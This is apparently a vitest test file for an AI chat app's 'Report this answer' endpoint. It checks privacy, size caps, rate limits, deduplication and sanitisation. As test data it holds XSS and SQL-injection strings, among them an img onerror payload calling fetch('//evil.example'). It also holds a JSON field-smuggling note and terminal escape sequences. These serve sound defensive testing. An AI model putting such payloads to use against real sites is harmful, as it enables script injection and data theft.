// POST /api/report ("Report this answer"). What a report holds and for how long, that it never holds an address,
// and the abuse cases: oversize, floods, markup and control characters in the note, the same report sent again.
// Fake AI only.
import { describe, it, expect } from "vitest";
import { readFileSync } from "node:fs";
import worker from "../../src/index.js";
import { createMockAI } from "../../src/mockai.js";
import { handleReport, cleanText, reportLimits, REPORT_REASONS, REPORT_TTL_S, REPORT_LIMITS, MAX_REPORT_BODY, MAX_NOTE, MAX_ANSWER, SUPPORT } from "../../src/report.js";
import { pacificDate, personId, rememberProof, sha256Hex, turnText } from "../../src/budget.js";
import { parseImageDataUrl } from "../../src/media.js";
import { fakeEnv, fakeKv, fakeLimiter, publicAssets, readSse, chatRequest, saltOf } from "../helpers.js";

const ctx = () => ({ waitUntil() {}, passThroughOnException() {} });
const IP = "203.0.113.9";
const UA = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_7 like Mac OS X) TestBrowser/1";
const post = (body, headers = {}, path = "/api/report") => new Request(`https://domi.dominares.org${path}`, {
  method: "POST",
  headers: { "content-type": "application/json", origin: "https://domi.dominares.org", "cf-connecting-ip": IP, "user-agent": UA, "cf-ipcountry": "US", ...headers },
  body: typeof body === "string" ? body : JSON.stringify(body),
});
const env = (o = {}) => fakeEnv({ AI: createMockAI(), REPORTS: fakeKv(), RL_IMAGE: fakeLimiter(), RL_VOICE: fakeLimiter(), ...o });
const send = (e, body, headers) => worker.fetch(post(body, headers), e, ctx());
const stored = (e) => e.REPORTS.puts.map((p) => JSON.parse(p.value));
const ANSWER = { kind: "answer", reason: "wrong", question: "Is the sky green?", answer: "Yes, the sky is green.", note: "It is blue." };

describe("a report: what is kept, and for how long", () => {
  it("keeps the answer, the question it answered, the reason and the note, for 30 days, and nothing else", async () => {
    const e = env();
    const res = await send(e, { ...ANSWER, page: "chat" });
    expect(res.status).toBe(200);
    const said = await res.json();
    expect(said).toEqual({ ok: true, id: expect.stringMatching(/^[0-9a-f]{8}$/) });
    expect(e.REPORTS.puts).toHaveLength(1);
    const [{ key, value, options }] = e.REPORTS.puts;
    expect(options).toEqual({ expirationTtl: 30 * 24 * 60 * 60 });
    expect(REPORT_TTL_S).toBe(2592000);
    expect(key).toMatch(/^r:\d{4}-\d\d-\d\dT\d\d:\d\d:\d\d\.\d{3}Z:[0-9a-f]{32}$/);
    const record = JSON.parse(value);
    expect(Object.keys(record).sort()).toEqual(["answer", "at", "cut", "id", "kind", "note", "page", "picture", "proven", "question", "reason", "v"]);
    expect(record).toMatchObject({ v: 1, page: "chat", kind: "answer", reason: "wrong", note: "It is blue.", question: "Is the sky green?", answer: "Yes, the sky is green.", picture: null, proven: false, cut: false });
    expect(key.endsWith(record.id)).toBe(true);
    expect(record.id.startsWith(said.id)).toBe(true);
  });

  it("never holds the sender's address, browser, place or any id of the person", async () => {
    const e = env();
    await send(e, ANSWER);
    await send(e, { ...ANSWER, note: "from IPv6" }, { "cf-connecting-ip": "2001:db8:abcd:12::7" });
    const day = pacificDate();
    const salt = await saltOf(e);
    const ids = [salt, await personId(salt, IP), await personId(salt, "2001:db8:abcd:12::/64"), await personId(salt, "v6/56:2001:db8:abcd:0"), await personId(salt, "v6/48:2001:db8:abcd")];
    expect(e.REPORTS.puts).toHaveLength(2);
    for (const { key, value } of e.REPORTS.puts) {
      const all = key + value;
      for (const secret of [IP, "203.0.113", "2001:db8", "TestBrowser", "iPhone", ...ids]) expect(all).not.toContain(secret);
      expect(all).not.toMatch(/"(ip|address|ua|userAgent|country|who|person)"/i);
    }
  });

  it("stores only the fields of the form: more of the conversation, a photo, or made-up fields are dropped", async () => {
    const e = env();
    const res = await send(e, {
      ...ANSWER,
      messages: [{ role: "user", content: "an earlier, private message" }],
      history: "the whole chat",
      photo: "data:image/jpeg;base64,AAAA",
      doc: { name: "secret.pdf", text: "the document" },
      ip: "198.51.100.1", proven: true, at: "1999-01-01T00:00:00.000Z", id: "0".repeat(32), v: 99, cut: true,
    });
    expect(res.status).toBe(200);
    const [record] = stored(e);
    expect(JSON.stringify(record)).not.toMatch(/earlier, private|whole chat|base64|secret\.pdf|the document|198\.51\.100/);
    expect(record).toMatchObject({ v: 1, proven: false, cut: false });
    expect(record.at).not.toMatch(/^1999/);
    expect(record.id).not.toBe("0".repeat(32));
  });

  it("a picture is reported by its fingerprint and the words it was drawn from, never the picture", async () => {
    const e = env();
    const hash = "ab".repeat(32);
    const res = await send(e, { kind: "picture", reason: "sexual", hash, prompt: "a lighthouse in fog", answer: "Here you go.", question: "should not be kept for a picture", image: "data:image/jpeg;base64,/9j/AAAA" });
    expect(res.status).toBe(200);
    const [record] = stored(e);
    expect(record).toMatchObject({ kind: "picture", reason: "sexual", picture: { hash, prompt: "a lighthouse in fog" }, answer: "", question: "" });
    // Domi's line next to the picture ("Here you go.") is not kept.
    expect(JSON.stringify(record)).not.toContain("Here you go");
    expect(JSON.stringify(record)).not.toContain("base64");
    // A fingerprint that is not 64 hex characters is not kept at all.
    await send(e, { kind: "picture", reason: "other", hash: "<script>", prompt: "a cat" });
    expect(stored(e)[1].picture).toEqual({ hash: "", prompt: "a cat" });
  });

  it("a picture's report keeps no line of Domi's and no question, however long, and they do not mark it as cut", async () => {
    const e = env();
    const res = await send(e, { kind: "picture", reason: "other", hash: "ab".repeat(32), prompt: "a lighthouse at dawn", answer: "y".repeat(20000), question: "q".repeat(7000) });
    expect(res.status).toBe(200);
    expect(stored(e)[0]).toMatchObject({ kind: "picture", answer: "", question: "", cut: false, picture: { hash: "ab".repeat(32), prompt: "a lighthouse at dawn" } });
  });

  it("says whether Domi really sent it in the last 2 hours: an answer, and a picture, made through the Worker", async () => {
    const e = env();
    const question = "tell me about tacos";
    const events = await readSse(await worker.fetch(chatRequest({ messages: [{ role: "user", content: question }] }), e, ctx()));
    const answer = events.filter((x) => x.event === "delta").map((x) => x.data.text).join("");
    expect(answer.length).toBeGreaterThan(10);
    await send(e, { kind: "answer", reason: "wrong", question, answer });
    await send(e, { kind: "answer", reason: "wrong", question, answer: answer + " And Domi never said this." });
    expect(stored(e).map((r) => r.proven)).toEqual([true, false]);

    const made = await (await worker.fetch(post({ prompt: "a lighthouse in fog" }, {}, "/api/image"), e, ctx())).json();
    const hash = await sha256Hex(parseImageDataUrl(made.image).bytes);
    await send(e, { kind: "picture", reason: "other", hash, prompt: made.prompt });
    await send(e, { kind: "picture", reason: "other", hash: "cd".repeat(32), prompt: made.prompt });
    expect(stored(e).slice(2).map((r) => r.proven)).toEqual([true, false]);
  });

  it("a Listen proof alone also counts (an answer whose question the page no longer has)", async () => {
    const e = env();
    await rememberProof(e, "say", "Domi said exactly this.");
    await rememberProof(e, "turn", turnText("q", "and this, to q"));
    await send(e, { kind: "answer", reason: "other", answer: "Domi said exactly this." });
    await send(e, { kind: "answer", reason: "other", question: "another q", answer: "and this, to q" });
    expect(stored(e).map((r) => r.proven)).toEqual([true, false]);
  });

  it("Study's reports say so", async () => {
    const e = env();
    await send(e, { ...ANSWER, page: "study" });
    await send(e, { ...ANSWER, note: "x", page: "<b>" });
    expect(stored(e).map((r) => r.page)).toEqual(["study", "chat"]);
  });

  it("the reasons are the short list on the form", () => {
    expect(REPORT_REASONS).toEqual(["sexual", "violent", "hate", "wrong", "other"]);
  });
});

describe("a report that makes no sense is refused and nothing is kept", () => {
  it.each([
    ["no reason", { ...ANSWER, reason: undefined }, "bad_reason"],
    ["a reason that is not on the list", { ...ANSWER, reason: "<img src=x onerror=alert(1)>" }, "bad_reason"],
    ["a reason from the prototype", { ...ANSWER, reason: "constructor" }, "bad_reason"],
    ["no kind", { ...ANSWER, kind: undefined }, "bad_request"],
    ["an unknown kind", { ...ANSWER, kind: "everything" }, "bad_request"],
    ["no answer", { ...ANSWER, answer: "   " }, "bad_request"],
    ["an answer that is not text", { ...ANSWER, answer: { toString: "x" } }, "bad_request"],
    ["a note that is not text", { ...ANSWER, note: ["a"] }, "bad_request"],
    ["a picture with neither fingerprint nor words", { kind: "picture", reason: "other" }, "bad_request"],
    ["a list", [ANSWER], "bad_request"],
    ["a bare string", '"report"', "bad_request"],
    ["not JSON", "{kind:", "bad_request"],
  ])("%s", async (_, body, code) => {
    const e = env();
    const res = await send(e, body);
    expect(res.status).toBe(400);
    expect((await res.json()).error.code).toBe(code);
    expect(e.REPORTS.puts).toHaveLength(0);
  });

  it("only Domi's own page may send one, and only by POST", async () => {
    const e = env();
    expect((await send(e, ANSWER, { origin: "https://evil.example" })).status).toBe(403);
    const get = await worker.fetch(new Request("https://domi.dominares.org/api/report"), e, ctx());
    expect(get.status).toBe(405);
    expect(e.REPORTS.puts).toHaveLength(0);
  });

  it("there is no route that reads reports back", async () => {
    const e = env({ ASSETS: publicAssets() });
    await send(e, ANSWER);
    for (const path of ["/api/report", "/api/reports", "/api/report/list", `/api/report/${stored(e)[0].id}`, "/reports"]) {
      const res = await worker.fetch(new Request(`https://domi.dominares.org${path}`, { headers: { accept: "application/json" } }), e, ctx());
      expect([404, 405], path).toContain(res.status);
      expect(await res.text(), path).not.toContain("the sky is green");
    }
  });
});

describe("oversize", () => {
  it("a body over 64 KB is refused, whatever its Content-Length says", async () => {
    const e = env();
    const big = JSON.stringify({ ...ANSWER, answer: "a".repeat(MAX_REPORT_BODY) });
    const honest = await send(e, big);
    expect(honest.status).toBe(413);
    expect((await honest.json()).error.code).toBe("too_big");
    const lying = await worker.fetch(new Request("https://domi.dominares.org/api/report", {
      method: "POST", headers: { "content-type": "application/json", origin: "https://domi.dominares.org", "cf-connecting-ip": IP, "content-length": "20" },
      body: new ReadableStream({ start(c) { c.enqueue(new TextEncoder().encode(big)); c.close(); } }), duplex: "half",
    }), e, ctx());
    expect(lying.status).toBe(413);
    expect(e.REPORTS.puts).toHaveLength(0);
  });

  it("a note over 500 characters is refused; one of exactly 500 is kept whole (counted in characters, not bytes)", async () => {
    const e = env();
    const res = await send(e, { ...ANSWER, note: "n".repeat(MAX_NOTE + 1) });
    expect(res.status).toBe(400);
    expect((await res.json()).error).toMatchObject({ code: "too_long", message: expect.stringContaining("500") });
    expect(e.REPORTS.puts).toHaveLength(0);
    const note = "🌮".repeat(MAX_NOTE);
    expect((await send(e, { ...ANSWER, note })).status).toBe(200);
    expect(stored(e)[0].note).toBe(note);
  });

  it("a very long answer, question or prompt is cut to its cap and marked", async () => {
    const e = env();
    await send(e, { ...ANSWER, answer: "a".repeat(MAX_ANSWER + 5000), question: "q".repeat(9000) });
    await send(e, { kind: "picture", reason: "other", prompt: "p".repeat(7000) });
    const [a, p] = stored(e);
    expect([a.answer.length, a.question.length, a.cut]).toEqual([16000, 6000, true]);
    expect([p.picture.prompt.length, p.cut]).toEqual([4000, true]);
    for (const { value } of e.REPORTS.puts) expect(value.length).toBeLessThan(30000);
  });

  it("no stored report can be larger than the body cap allows", () => {
    expect(MAX_REPORT_BODY).toBe(64 * 1024);
    expect(MAX_NOTE).toBe(500);
  });
});

describe("floods", () => {
  it("the rate limit comes first, in its own bucket per person, before the body is read", async () => {
    const e = env({ RL_CHAT: fakeLimiter(3) });
    const codes = [];
    for (let i = 0; i < 5; i++) codes.push((await send(e, "{not json")).status);
    expect(codes).toEqual([400, 400, 400, 429, 429]);
    // its own bucket: chat is not used up by reports, and another person is not affected
    expect((await worker.fetch(chatRequest({ messages: [{ role: "user", content: "hi" }] }), e, ctx())).status).toBe(200);
    expect((await send(e, ANSWER, { "cf-connecting-ip": "203.0.113.10" })).status).toBe(200);
  });

  it("one whole IPv6 /48 shares the network-wide rate limit, like every API route", async () => {
    const e = env({ RL_WIDE: fakeLimiter(4) });
    const codes = [];
    for (let i = 0; i < 6; i++) codes.push((await send(e, { ...ANSWER, note: `n${i}` }, { "cf-connecting-ip": `2001:db8:1:${i.toString(16)}::1` })).status);
    expect(codes).toEqual([200, 200, 200, 200, 429, 429]);
  });

  it("one person: 10 reports a day, then the support address; other people are still heard", async () => {
    const e = env();
    const codes = [];
    for (let i = 0; i < 13; i++) codes.push((await send(e, { ...ANSWER, note: `different note ${i}` })).status);
    expect(codes).toEqual([...Array(10).fill(200), 429, 429, 429]);
    const refused = await (await send(e, { ...ANSWER, note: "one more" })).json();
    expect(refused.error).toMatchObject({ code: "reports_share", message: expect.stringContaining(SUPPORT) });
    expect(e.REPORTS.puts).toHaveLength(10);
    expect((await send(e, ANSWER, { "cf-connecting-ip": "203.0.113.10" })).status).toBe(200);
    expect(REPORT_LIMITS).toEqual({ person: 10, net56: 20, net48: 40, day: 200 });
  });

  it("rotating /64s inside one IPv6 network does not buy more: 20 a day for a /56, 40 for a /48", async () => {
    const e = env();
    let ok = 0;
    for (let i = 0; i < 64; i++) ok += (await send(e, { ...ANSWER, note: `home ${i}` }, { "cf-connecting-ip": `2001:db8:aa:${i.toString(16)}::1` })).status === 200;
    expect(ok).toBe(20);
    const e2 = env();
    let site = 0;
    for (let i = 0; i < 120; i++) site += (await send(e2, { ...ANSWER, note: `site ${i}` }, { "cf-connecting-ip": `2001:db8:bb:${(i << 8).toString(16)}::1` })).status === 200;
    expect(site).toBe(40);
    const said = await (await send(e2, { ...ANSWER, note: "again" }, { "cf-connecting-ip": "2001:db8:bb:ff00::1" })).json();
    expect(said.error.message).toMatch(/your network/);
    expect((await send(e2, ANSWER, { "cf-connecting-ip": "2001:db8:cc::1" })).status).toBe(200);
  });

  it("everybody together: 200 a day, then the support address, and nothing more is written", async () => {
    const e = env();
    let ok = 0;
    for (let i = 0; i < 230; i++) ok += (await send(e, { ...ANSWER, note: `flood ${i}` }, { "cf-connecting-ip": `198.51.${i >> 8}.${i & 255}` })).status === 200;
    expect(ok).toBe(200);
    expect(e.REPORTS.puts).toHaveLength(200);
    const res = await send(e, { ...ANSWER, note: "a real one" }, { "cf-connecting-ip": "192.0.2.1" });
    expect(res.status).toBe(429);
    expect((await res.json()).error).toMatchObject({ code: "reports_full", message: expect.stringContaining(SUPPORT) });
    // 200 a day for 30 days is the most that can ever be kept
    expect(REPORT_LIMITS.day * 30).toBe(6000);
  });

  it("production runs on those numbers: only the mock server, never deployed, is given more", () => {
    const config = readFileSync(new URL("../../wrangler.jsonc", import.meta.url), "utf8");
    expect(config.match(/"REPORTS_PER_(PERSON|DAY)"/g)).toHaveLength(2);
    expect(config.indexOf('"REPORTS_PER_PERSON"')).toBeGreaterThan(config.indexOf('"mock": {'));
    expect(reportLimits({})).toEqual(REPORT_LIMITS);
    expect(reportLimits({ REPORTS_PER_PERSON: "500", REPORTS_PER_DAY: "2000" })).toEqual({ person: 500, net56: 1000, net48: 2000, day: 2000 });
    for (const bad of ["0", "-5", "lots", "1.5", ""]) expect(reportLimits({ REPORTS_PER_PERSON: bad, REPORTS_PER_DAY: bad })).toEqual(REPORT_LIMITS);
  });

  it("the day's counts live in the day's ledger under hashed ids and are deleted with it", async () => {
    const e = env();
    await send(e, ANSWER);
    const day = pacificDate();
    const ledger = e.BUDGET.get(day);
    const keys = [...ledger.ctx.storage.map.keys()].filter((k) => k.startsWith("rep:"));
    expect(keys.sort()).toEqual(["rep:day", `rep:id:${stored(e)[0].id}`, `rep:who:${await personId(await saltOf(e), IP)}`].sort());
    expect(keys.join()).not.toContain(IP);
    const until = await ledger.ctx.storage.get("whoUntil");
    expect(until).toBeGreaterThan(Date.now() + 29 * 60 * 60 * 1000);
    await ledger.ctx.storage.put("whoUntil", Date.now() - 1);
    await ledger.alarm();
    expect([...ledger.ctx.storage.map.keys()].filter((k) => k.startsWith("rep:") || k.startsWith("who:"))).toEqual([]);
  });
});

describe("markup and control characters", () => {
  const NASTY = '<script>alert(1)</script><img src=x onerror="fetch(\'//evil.example\')"> "; DROP TABLE reports; -- {{7*7}} ${7*7}';

  it("markup in the note is kept as the plain text it is, and never comes back in the answer to the page", async () => {
    const e = env();
    const res = await send(e, { ...ANSWER, note: NASTY });
    expect(res.status).toBe(200);
    expect(res.headers.get("content-type")).toBe("application/json; charset=utf-8");
    expect(res.headers.get("x-content-type-options")).toBe("nosniff");
    expect(res.headers.get("cache-control")).toBe("no-store");
    expect(await res.text()).not.toMatch(/script|onerror|DROP/);
    expect(stored(e)[0].note).toBe(NASTY);
    // stored as one JSON string: it cannot add or change a field of the record
    expect(Object.keys(stored(e)[0])).toHaveLength(12);
    const sneaky = await send(e, { ...ANSWER, note: 'x","proven":true,"reason":"hate' });
    expect(sneaky.status).toBe(200);
    expect(stored(e)[1]).toMatchObject({ proven: false, reason: "wrong", note: 'x","proven":true,"reason":"hate' });
  });

  it("escape sequences, control characters and text-direction tricks are taken out (a report is read in a terminal)", async () => {
    const e = env();
    const ESC = String.fromCharCode(27);
    const note = `red ${ESC}[31malert${ESC}[0m bell${String.fromCharCode(7)} null${String.fromCharCode(0)} c1${String.fromCharCode(0x9b)}2J rlo${String.fromCharCode(0x202e)}txt zw${String.fromCharCode(0x200b)}sp bom${String.fromCharCode(0xfeff)} line${String.fromCharCode(0x2028)}sep`;
    await send(e, { ...ANSWER, note, answer: `one\r\ntwo\tthree${ESC}]0;title${String.fromCharCode(7)}`, question: `q${ESC}c` });
    const [r] = stored(e);
    expect(r.note).toBe("red [31malert[0m bell null c12J rlotxt zwsp bom linesep");
    expect(r.answer).toBe("one\ntwo\tthree]0;title");
    expect(r.question).toBe("qc");
    for (const field of [r.note, r.answer, r.question]) expect(field).not.toMatch(/[\u0000-\u0008\u000b-\u001f\u007f-\u009f\u200b-\u200f\u2028-\u202e\u2060-\u206f\ufeff]/);
  });

  it("cleanText: text only, trimmed, cut by characters", () => {
    expect(cleanText("  hi  ", 10)).toEqual({ text: "hi", cut: false });
    expect(cleanText(undefined, 10)).toEqual({ text: "", cut: false });
    expect(cleanText(42, 10)).toEqual({ text: "", cut: false });
    expect(cleanText("🌮🌮🌮", 2)).toEqual({ text: "🌮🌮", cut: true });
  });
});

describe("the same report sent again", () => {
  it("is stored once and counted once, and the page is still told it arrived", async () => {
    const e = env();
    const first = await (await send(e, ANSWER)).json();
    const again = [];
    for (let i = 0; i < 30; i++) again.push(await (await send(e, ANSWER)).json());
    expect(e.REPORTS.puts).toHaveLength(1);
    expect(again.every((a) => a.ok === true && a.again === true && a.id === first.id)).toBe(true);
    // the replays used up none of the person's ten for the day
    const codes = [];
    for (let i = 0; i < 9; i++) codes.push((await send(e, { ...ANSWER, note: `other ${i}` })).status);
    expect(codes).toEqual(Array(9).fill(200));
    expect(e.REPORTS.puts).toHaveLength(10);
  });

  it("from another address it is still the same report: stored once", async () => {
    const e = env();
    await send(e, ANSWER);
    const other = await (await send(e, ANSWER, { "cf-connecting-ip": "198.51.100.50" })).json();
    expect(other.again).toBe(true);
    expect(e.REPORTS.puts).toHaveLength(1);
  });

  it("an id sent by the page is ignored: a report cannot be aimed at another one's place", async () => {
    const e = env();
    await send(e, ANSWER);
    const [victim] = stored(e);
    const res = await send(e, { ...ANSWER, note: "a different report", id: victim.id, key: e.REPORTS.puts[0].key });
    expect(res.status).toBe(200);
    expect(e.REPORTS.puts).toHaveLength(2);
    expect(e.REPORTS.puts[1].key).not.toBe(e.REPORTS.puts[0].key);
    expect(stored(e)[1].id).not.toBe(victim.id);
    expect(JSON.parse(e.REPORTS.map.get(e.REPORTS.puts[0].key).value).note).toBe("It is blue.");
  });

  it("the id comes from what the report says: any change is another report", async () => {
    const e = env();
    await send(e, ANSWER);
    await send(e, { ...ANSWER, reason: "other" });
    await send(e, { ...ANSWER, page: "study" });
    await send(e, { ...ANSWER, answer: ANSWER.answer + "!" });
    expect(new Set(stored(e).map((r) => r.id)).size).toBe(4);
  });
});

describe("when a report cannot be kept the page is told to use the support address, and nothing is counted", () => {
  it("no REPORTS namespace (not set up yet)", async () => {
    const e = env({ REPORTS: undefined });
    const res = await send(e, ANSWER);
    expect(res.status).toBe(503);
    expect((await res.json()).error).toMatchObject({ code: "no_store", message: expect.stringContaining(SUPPORT) });
    expect([...e.BUDGET.objs.values()].flatMap((o) => [...o.ctx.storage.map.keys()]).filter((k) => k.startsWith("rep:"))).toEqual([]);
  });

  it("the write fails: the same report can be sent again, and is stored then", async () => {
    const kv = fakeKv();
    const put = kv.put.bind(kv);
    let broken = true;
    kv.put = async (...a) => { if (broken) throw new Error("KV is down"); return put(...a); };
    const e = env({ REPORTS: kv });
    const res = await send(e, ANSWER);
    expect(res.status).toBe(503);
    expect((await res.json()).error.code).toBe("no_store");
    broken = false;
    const retry = await (await send(e, ANSWER)).json();
    expect(retry).toEqual({ ok: true, id: expect.any(String) });
    expect(kv.puts).toHaveLength(1);
    expect(await e.BUDGET.get(pacificDate()).ctx.storage.get("rep:day")).toBe(1);
  });

  it("handleReport by itself answers the same way without a ledger", async () => {
    const res = await handleReport(post(ANSWER), { REPORTS: fakeKv() }, {});
    expect(res.status).toBe(503);
  });
});
